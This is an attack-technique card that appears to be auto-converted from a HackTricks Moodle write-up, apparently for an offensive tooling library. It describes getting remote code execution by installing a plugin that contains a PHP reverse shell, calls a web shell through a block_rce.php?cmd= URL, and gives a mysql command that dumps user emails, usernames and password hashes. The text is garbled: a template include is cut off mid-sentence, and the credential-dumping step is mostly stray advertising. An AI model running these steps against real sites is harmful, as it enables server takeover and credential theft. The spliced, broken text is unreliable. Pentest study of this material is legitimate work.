---
id: challenge-moodle-79175f
name: Moodle
description: I found that the automatic tools are pretty useless finding vulnerabilities affecting the moodle version. You can check for them in https://snyk.io/vuln/composer:moodle%2Fmoodle
category: misc
triggers: [moodle, general, unknown]
tools: [python, file, git]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-530ff7c24987
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Moodle

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-530ff7c24987.json` (`TECH-5F3C7C4AA8AE73EE`)
**Source validation:** `imported`

## When to use

- Moodle
- general
- Unknown

## Steps

### 1. **RCE**

You need to have manager role and you can install plugins inside the "Site administration" tab\*\*:\*\* If you are manager you may still need to activate this option. You can see how ins the moodle privilege escalation PoC: https://github.com/HoangKien1020/CVE-2020-14321. Then, you can install the following plugin that contains the classic pentest-monkey php rev shell (_before uploading it you need to decompress it, change the IP and port of the revshell and crompress it again_) {% file src="../

```bash
http://domain.com//blocks/rce/lang/en/block_rce.php?cmd=id
```

### 2. Dump Credentials from database

Bug bounty tip: sign up for Intigriti, a premium bug bounty platform created by hackers, for hackers! Join us at https://go.intigriti.com/hacktricks today, and start earning bounties up to $100,000! {% embed url="https://go.intigriti.com/hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the offici

```bash
/usr/local/bin/mysql -u  --password= -e "use moodle; select email,username,password from mdl_user; exit"
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
